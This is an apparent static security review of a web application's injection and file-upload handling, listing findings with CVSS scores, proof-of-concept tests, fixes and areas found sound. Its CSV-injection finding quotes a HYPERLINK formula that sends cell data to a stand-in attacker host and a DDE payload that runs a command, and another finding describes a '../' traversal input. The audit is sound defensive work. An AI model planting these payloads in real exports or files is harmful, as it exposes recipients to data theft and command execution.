# Static review — Injection and file handling (develop, 2026-11-10)

Reviewer scope: SQL injection, command/OS injection, template/expression/deserialisation injection,
spreadsheet formula injection, path traversal and upload/download handling.
Baseline read first: CLAUDE.md "Security Controls", `docs/security/security-remediation-tracker.md`
(no overlap with SEC-0xx/1xx rows found; nothing marked fixed was found re-opened in this area).

PoC file (all PoCs, one file):
`security-assessment/evidence/static-poc/injection/test_poc_injection_files.py`
Run: `.venv/bin/python3 -m pytest <file> -q -p no:cacheprovider` from repo root → **5 passed** (2.9 s).
Isolation: temp SQLite (`core.database.DB_PATH` → tmp_path, identity backend forced to sqlite), `app.UPLOAD_DIR` → tmp_path,
httpx ASGITransport, every background job stubbed. `git status` unchanged after the run.

## Summary

| ID | Title | Status | Severity (CVSS 3.1) |
|---|---|---|---|
| INJ-01 | Zip-bomb guard (`check_zip_bomb`) only applied on some upload paths | CONFIRMED | Medium 6.5 |
| INJ-02 | CSV formula injection in KG module test-case export | CONFIRMED | Medium 5.4 |
| INJ-03 | Release code reaches a filesystem path unvalidated (`release_engine._load_structural_features`) | CONFIRMED (case-insensitive FS) | Low 3.1 |
| INJ-04 | `neutralize_text()` misses DDE payloads that start with a digit; helper is also unused | WEAKNESS | Low |
| INJ-05 | `/api/batch/upload` accepts any file type, buffers everything, never processes it | WEAKNESS | Low |
| INJ-06 | Several upload routes buffer the whole body before their size check | WEAKNESS | Low |
| INJ-07 | Claude Code CLI invoked with the prompt as a positional argument (no `--` separator) | INFORMATIONAL | – |
| INJ-08 | Content-Disposition built from a raw path parameter | INFORMATIONAL | – |
| INJ-09 | Build scripts / sample data served from the public static tree | INFORMATIONAL | – |
| INJ-10 | Hand-off (isolation reviewer): `/api/intelligence/compare` reads every tenant's impact-analysis KB entries | POTENTIAL (other area) | – |

Counts: 3 CONFIRMED (2 Medium, 1 Low), 3 WEAKNESS (Low), 3 INFORMATIONAL, 1 POTENTIAL hand-off. **No SQL injection,
no OS command injection, no eval/pickle/yaml/template injection, no XXE, no zip-slip, no download-path traversal found.**

---

## INJ-01 — Zip-bomb guard applied inconsistently across upload routes — CONFIRMED

- **Where:** guard lives in `core/security_utils.py:32` (`check_zip_bomb`) and is called from `app.py:1877-1883`
  (`_write_temp_file`) and `core/config_platform/routes.py:334-338` only. Routes that open Office/ZIP containers without it:
  - `app.py:9392-9425` `POST /api/copilot/projects/{project_id}/upload` (owner; analyst+) — stores file, background
    `_ingest_client_doc_bg` → `extract_client_doc_text` parses .docx/.xlsx.
  - `app.py:5033-5110` `POST /batch/upload` (any signed-in user) — outer ZIP is size-capped per member, but each extracted
    inner `.docx/.xlsx` is never passed to `check_zip_bomb` (only `_validate_upload` on 2 KB of header).
  - `app.py:4541-4620` `POST /kb/upload` (project member) — `.xlsx` → `openpyxl.load_workbook` (`app.py:4752`), `.docx` →
    `parse_document` synchronously in the request.
  - `app.py:4642-4700` `POST /api/kb/smart-ingest` (project member) — temp file → parser.
  - `app.py:5410-5480` Config Review upload (`file` + `previous_file`, `.xlsx/.xlsm`) → `reviewer.parse_workbook`.
  - `core/automation_studio/routes.py:1658-1676` `POST /api/studio/projects/{id}/sources` → `discovery.extract_text`
    (`python-docx`, `core/automation_studio/discovery.py:62`).
- **Root cause:** the guard is wired into one helper (`_write_temp_file`) instead of the parse layer
  (`core/document_parser.py::parse_document` / `validate_upload`), so every route that writes or parses bytes another way
  silently skips it.
- **PoC:** `test_poc_injection_files.py::test_f1_guard_itself_rejects_the_payload` and
  `::test_f1_upload_route_rejects_but_copilot_and_batch_routes_accept`. A 0.5 MB `.docx` whose `word/document.xml`
  declares 520 MiB:
  - `check_zip_bomb(data)` raises `UnsafeUploadError` (guard recognises it);
  - `POST /upload` → `422 ... unsafe` (control);
  - **`assert r_copilot.status_code == 200 and r_copilot.json()["status"] == "queued"` and the stored bytes equal the bomb;**
  - **`assert r_batch.status_code == 202` and the inner `inner.docx` is handed to `run_batch_job` unchanged.**
  (The payload was never decompressed in the test; background parsers were stubbed.)
- **Impact:** an authenticated low-privilege user can make the single uvicorn process inflate hundreds of MB to GBs per
  request (copilot route allows 20 MB compressed ≈ 20 GB declared; the KB/config-review routes parse inline in the request
  path), exhausting memory and taking the portal down (watchdog restart loop).
- **CVSS 3.1:** `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = **6.5 Medium**. **CWE-409** (Improper Handling of Highly
  Compressed Data). **OWASP 2021:** A04 Insecure Design (resource consumption).
- **Fix:** call `check_zip_bomb()` inside `core/document_parser.py::validate_upload` *and* at the top of
  `parse_document`/`parse_document_units`/`extract_client_doc_text`/`discovery.extract_text`/`_parse_excel_test_cases`/
  `reviewer.parse_workbook` (read the file bytes or pass the path to a path-based variant), and in `/batch/upload` run it on
  each extracted member before `file_entries.append`. Prefer one `safe_open_office(path)` helper used by every parser.
- **Regression test:** parametrise over every upload route in the route inventory with the same bomb `.docx`/`.xlsx`;
  assert 422 for each (stub background tasks).

## INJ-02 — CSV formula injection in KG module test-case export — CONFIRMED

- **Where:** `app.py:10606` `GET /api/knowledge-graph/modules/{module_name}/test-cases/download?fmt=csv`;
  sink `app.py:10778-10788` (and the ImportError fallback `app.py:10796-10803`): `csv.DictWriter(...).writerows(records)`
  with no neutralisation. Fields come from KG test-case names/props and KB steps/test data (`app.py:10700-10770`).
- **Reach:** any signed-in user (viewer+) for the modules/projects they can see; admins see all. Content is
  attacker-influenceable by any project member who can create test cases (KB `.xlsx` test-case upload, generation from an
  uploaded document, Studio/scenario producers that seed the KG).
- **Root cause:** CLAUDE.md states "CSV sinks use `neutralize_text()`", but `neutralize_text` has no callers; only the
  event-leads export uses `csv_safe` (`app.py:6650-6661`). The `.xlsx` branch of the same route is hardened (`app.py:10965`).
- **PoC:** `::test_f2_kg_module_csv_export_emits_live_formula` — seeds a test case named
  `=HYPERLINK("http://attacker.invalid/?d="&A2,"Open details")` and `test_data` `-2+3+cmd|' /C calc'!A0`;
  **`assert rows[0]["Test Case"] == payload and rows[0]["Test Case"].startswith("=")`** and
  **`assert rows[0]["Test Data"].startswith("-2+3+cmd|")`**; contrast assertion shows the `fmt=xlsx` output of the same
  route stores it as a string (`data_type != "f"`).
- **Impact:** a recipient opening the CSV in Excel/LibreOffice gets live formulas (data exfiltration via HYPERLINK/
  WEBSERVICE, DDE command execution prompts on older/unhardened Excel).
- **CVSS 3.1:** `AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N` = **5.4 Medium**. **CWE-1236**. **OWASP 2021:** A03 Injection.
- **Fix:** wrap every cell: `writer.writerows({k: csv_safe(v) for k, v in r.items()} for r in records)` in both CSV
  branches; make `csv_safe` the single CSV helper (see INJ-04) and correct the CLAUDE.md line.
- **Regression test:** a test that greps `app.py`/`core/` for `csv.writer`/`DictWriter` and requires `csv_safe` in the same
  function (mirrors `tests/test_excel_hardening_wiring.py`), plus the PoC above as a unit test.

## INJ-03 — Release code used as a file path without validation — CONFIRMED (case-insensitive filesystems)

- **Where:** `core/oracle_intelligence/release_engine.py:303-325` `_load_structural_features(release)` →
  `data/release_features / f"{release.upper()}.json"`; reached from `app.py:11031` `GET /api/intelligence/compare` and
  `app.py:11046` `GET /api/intelligence/download` (`from_release`/`to_release` query params, any signed-in user).
  Every other release-keyed reader validates the code (`core/release_whats_new.py:59-63` `_RELEASE_CODE_RE`,
  `core/release_explorer.py:23-31`).
- **PoC:** `::test_f3_release_engine_reads_json_outside_release_features` — writes `leak.json` under pytest's tmp dir,
  passes `os.path.relpath(...)` (`../../../../…/leak`) as the release; **`assert data["Payables"][0]["description"] ==
  "SENTINEL-OUTSIDE-DATA-DIR"`**. Passed on this macOS (APFS, case-insensitive) checkout. On a case-sensitive Linux
  host `.upper()` restricts traversal to upper-case path components and a `.JSON` file, which largely neuters it — the
  production server OS is not yet known (scope doc §6 item 6).
- **Impact:** limited. The file must parse as JSON and only `{module: [{feature_id, description…}]}` shaped content whose
  module names also appear in the release's KB impact data is reflected in the response; otherwise it is a file-existence/
  parse oracle. Still an unvalidated path built from user input.
- **CVSS 3.1:** `AV:N/AC:H/PR:L/UI:N/S:U/C:L/I:N/A:N` = **3.1 Low**. **CWE-22**. **OWASP 2021:** A01 Broken Access Control.
- **Fix:** validate `from_release`/`to_release` with the shared `^\d{2}[A-D]$` regex at the route (422) and inside
  `_load_structural_features`; additionally `resolve()` and assert the result is under `data/release_features`.
- **Regression test:** `GET /api/intelligence/compare?from_release=../../x&to_release=26D` → 422; unit test that
  `_load_structural_features("../x")` returns `{}`.

## INJ-04 — `neutralize_text()` bypass and dead code — WEAKNESS

- **Where:** `core/excel_safety.py:69-79`. Leaves `+`/`-`/`@` values alone when the 2nd char is a digit, so the classic
  `-2+3+cmd|' /C calc'!A0` passes through unchanged. No caller exists today (grep), so not exploitable now; `csv_safe`
  (`core/security_utils.py:56`) does neutralise it.
- **PoC (unit, documents the gap):** `::test_f2b_neutralize_text_misses_dde_payload_starting_with_a_digit` —
  `assert neutralize_text(p) == p` while `assert csv_safe(p).startswith("'")`.
- **CWE-1236 / A03.** Fix: delete `neutralize_text` or make it delegate to `csv_safe`; keep one helper. If numeric-looking
  negatives must be preserved, only skip values that fully match a number regex.

## INJ-05 — `/api/batch/upload` is an unvalidated, non-functional upload sink — WEAKNESS

- **Where:** `app.py:12871-12911`. Reads every multipart part fully into memory (`await value.read()`), no extension
  allow-list, no per-file size cap (only the 1024 MB request-guard ceiling), stores `project_id` from the form unverified,
  and `BatchProcessor.create_batch` (`core/batch_processor.py:62-97`) never schedules `run_batch` — nothing ever processes
  the files. Reachable by any signed-in user.
- **Impact:** memory pressure per request (up to ~1 GB buffered), plus attack-surface with no product value.
- **CWE-434 / CWE-770; A04.** Fix: remove the route (the `/batch/upload` route is the working one) or give it the same
  extension allow-list, `_read_upload_limited`, `check_zip_bomb` and `resolve_scope(project_id)`.

## INJ-06 — Full-body buffering before size checks — WEAKNESS

- `app.py:3246` `/video/upload` and the enterprise video route (`app.py:~3500`), `app.py:~3551/3609` FDD routes
  (`await uploaded.read()`), `app.py:9417` copilot upload (`content = await file.read()` then 20 MB check), Config Review
  (`app.py:~5443`, both files). Bounded only by `core/request_guard.py` (1024 MB). Use `_read_upload_limited(file, max_mb)`
  everywhere. CWE-770, A04, Low.

## INJ-07 — Claude Code CLI: prompt passed as a positional argv element — INFORMATIONAL

- `core/test_generator.py:476-498`: `["claude", "-p", user_prompt, "--system-prompt", ...]`, no shell (safe from shell
  injection). `-p` is a boolean flag in the CLI, so `user_prompt` is a positional argument; a prompt that began with `--`
  would be parsed as an option. All observed prompts start with fixed template text (e.g. `core/chat_router.py:121`), so
  no user-controlled leading `-` was found. Hardening: insert `"--"` before the prompt or feed it on stdin. CWE-88.

## INJ-08 — Content-Disposition from a raw path parameter — INFORMATIONAL

- `app.py:10776-10787`: `safe_name = module_name.replace(" ", "_").replace("/", "-")` then
  `filename="{safe_name}_test_cases.csv"`. A `"` or `;` alters the header's parameters; CR/LF and non-Latin-1 are
  rejected by uvicorn/Starlette (500, not splitting). Use `re.sub(r"[^A-Za-z0-9._-]", "_", ...)` like `_file_part`.
  CWE-113 (not exploitable for splitting).

## INJ-09 — Public static tree serves build scripts and sample data — INFORMATIONAL

- `app.py:13077-13117` (marketing subtree, path-traversal-safe) and the catch-all `StaticFiles` mount (`app.py:13161`)
  serve `static/marketing/oracle-ai-site/{build_site.py,pages.py,build_variant_c.py}` and
  `static/sample_data/*.xlsx|.txt` to anonymous callers. No secrets were looked for in content; flag for the
  attack-surface reviewer to confirm intended exposure.

## INJ-10 — Hand-off to the isolation reviewer — POTENTIAL (outside this area)

- `core/oracle_intelligence/release_engine.py:251-290` `_load_release_data` globs every file in
  `knowledge_base/impact_analysis/` and merges all tenants' impacted modules for a release, with no project scope; served
  to any signed-in user by `/api/intelligence/compare` and `/download`. Not validated here.
- Related: `GET /api/copilot/projects/{project_id}/release-cycles/{release}/evidence-pack` (`app.py:7329-7349`) calls
  `get_or_create_cycle(project_id, release)` with an unvalidated release string — a GET that creates DB state (pilot
  project only). Worth a look by the authz/business-logic reviewer.

---

## Checked and found sound

**SQL injection (every f-string / concatenated SQL site, 79 hits reviewed):**
- `core/config_platform/store.py:291-312` `_insert`/`_update` and `:534-541` `compare_and_set_state` — column names only
  from code-defined dicts / allow-list (`create_integration` filters to `allowed`, `:426-433`); routes pass fixed keys
  (`core/config_platform/routes.py:231,246`).
- `core/automation_studio/store.py:443-465` `_insert`/`_update` — callers build dicts from fixed keys or allow-lists
  (`update_environment` uses `ENV_FIELDS` `:504-515`, `update_test_meta` `:686-692`, `update_object_meta` `:841-847`,
  `save_suite`/`save_process`/`add_run_step` fixed keys); `update_schedule` only called with fixed keys
  (`core/automation_studio/routes.py:1201`, `service.py:206,215`). `:1434` table name internal.
- `core/database.py:4732-4757` `update_release_cycle` — explicit column allow-list. `:5370-5435` flow-version updates —
  `timestamp_field` from `_TIMESTAMP_FIELD_FOR_STATUS` constant map (`core/automation_flow_engine.py:231`), fixed column
  map. `:1603-1775`, `:2104-2275`, `:2909` migration/PRAGMA DDL use internal names. `:2645`, `:4422`, `:4903`, `:5050`
  IN-lists are `?` placeholders. `:3104-3199` kb_tc_index queries — interpolated parts are constants.
- `core/kb_scoped_queries.py:89-138` (constants + `?`; `LIMIT {_CANDIDATE_WINDOW}` is a module constant),
  `core/kb_eligibility.py:320-573`, `core/kb_design_references.py:361-398`, `core/kb_quarantine_inspection.py:35-60`,
  `core/release_knowledge.py:292`, `core/otm_scenario_library.py:762,905,1486`, `core/audit.py:220-248`,
  `core/telemetry/client.py:195-210`, `core/data_retention.py:343-420` (policy constants) — all values bound.
- `core/knowledge_graph/graph.py:110-131` (temp-view scoping, bound ids), `:279-285`, `:349` (`ORDER BY` from a 2-value
  ternary), `:556`, `:650-715` (scope clauses are constants, values bound), `:794`.
- `app.py:10683` KG module query (`m.name = ?`, scope IN-list placeholders).
- Studio `sort`/`order` (`core/automation_studio/routes.py:636-663`) — allow-listed and applied in Python, never in SQL.
- PostgreSQL shim `core/repository.py:119-160` — placeholder translation is literal-aware; no value interpolation.
- LIKE patterns (`find_entities`, Studio `q`) bind `%term%` as a parameter — wildcard characters are not escaped
  (search-semantics only, no injection).

**Command / OS injection:** only `subprocess` sites are `core/test_generator.py:79` (git, fixed argv),
`:495` (Claude CLI, list argv, see INJ-07), `core/fusion_environment.py:120,141` (list argv; `environment_name`,
`oauth_client_id`, scopes validated by `validate_registration` `:59-71`, pod URL normalised by `validate_https_url`
`:52-56`; properties file lines cannot carry `\n` — urlparse strips it and scopes reject `\n\r=`; admin-only routes),
`core/fscr/session_tools.py:387-391` (list argv, `stdin=DEVNULL`, minimal env, `_validate_args` `:331-366` denies
`--properties`/auth flags and confines path args to the workspace/checkout). No `shell=True`, `os.system`, `os.popen`.

**Template / expression / deserialisation:** no `eval`/`exec`/`pickle`/`yaml.load`/`marshal`/Jinja2 on user data;
`core/prompt_store/store.py:135` uses `string.Template.safe_substitute`. Playwright `page.evaluate` calls use fixed
scripts (`core/automation_studio/playwright_driver.py:127,467,546`).

**XXE:** `defusedxml 0.7.1` installed and openpyxl 3.1.5 reports `DEFUSEDXML=True`; python-docx 1.2.0 parser uses
`resolve_entities=False` (`docx/oxml/parser.py:19`); no direct `etree`/`minidom`/`sax` parsing of uploads in app code;
`xlrd` not installed (no legacy xls XML parsing).

**Workbook formula injection:** every `wb.save` is immediately preceded by `harden_workbook` — `app.py:5010, 10966,
11226, 11895, 12179`; `core/config_output_builder.py:529`; `core/implementation_readiness.py:253`;
`core/video_output_builder.py:237`; `core/configuration_review.py:820`; `core/release_evidence_pack.py:66`;
`core/impact_output_builder.py:960`; `core/output_builder.py:710, 903`; `core/estimation_output_builder.py:516`;
`generators/fdd_excel_export.py:188`. `is_safe_formula` (`core/excel_safety.py:48-66`) blocks DDE (`|`), external refs,
URLs and non-allow-listed functions incl. `_xlfn.` prefixes. Event-leads CSV uses `csv_safe` (`app.py:6650-6661`).

**Upload filename handling / zip-slip:** `_write_temp_file` stores `uuid4()_` + `Path(filename).name` (`app.py:1884`);
`/batch/upload` member names → `Path(member).name`, declared and actually-written size capped per member and in total
(`app.py:5085-5106`); copilot upload uses a generated name (`app.py:9415`); Studio agent evidence `Path().name` + `_SAFE_NAME`
regex + `.jpg/.png` + 5 MB (`core/automation_studio/routes.py:2087-2098`); design documents and smart-ingest use
`NamedTemporaryFile` with only the suffix from the user name; KB files named with `safe_fs_token` (`core/knowledge_base.py:240-245,
1160`); KB glob lookups glob-escape ids (`core/knowledge_base.py:1066, 1722, 807`). No `extractall` anywhere.

**Download / serve paths:** `/download/{job_id}` serves only the server-recorded artifact path (`app.py:4205-4237`);
`/api/config-download` basename + `ConfigReview_` prefix + `.owner` sidecar (`app.py:5661-5697`); Studio evidence
`_SAFE_NAME` + `resolve()` containment (`core/automation_studio/routes.py:1265-1280`); release-explorer images regex-gated
(`core/release_explorer.py:23-25, 91-97`); marketing/assets/event-booth routes resolve before containment check
(`app.py:13094-13117`), `/{slug}/` allow-listed (`app.py:13124-13142`); output file names from user values pass through
`_file_part` / `re.sub` (`core/output_builder.py:101-107`, `core/impact_output_builder.py:23-29`,
`core/config_output_builder.py:523`, `core/release_evidence_pack.py:186`); `_catalog_path` sanitises `client_name`
(`core/project_config.py:206-208`); `/api/knowledge-graph/modules/{m}/test-cases/download` step-file lookup replaces `/`
so it cannot leave `knowledge_base/test_steps/` (`app.py:10652-10654`). Readiness ingestion filters release/pillar
against the configured catalogue (`core/copilot/ingestion/oracle_readiness_ingester.py:592`).
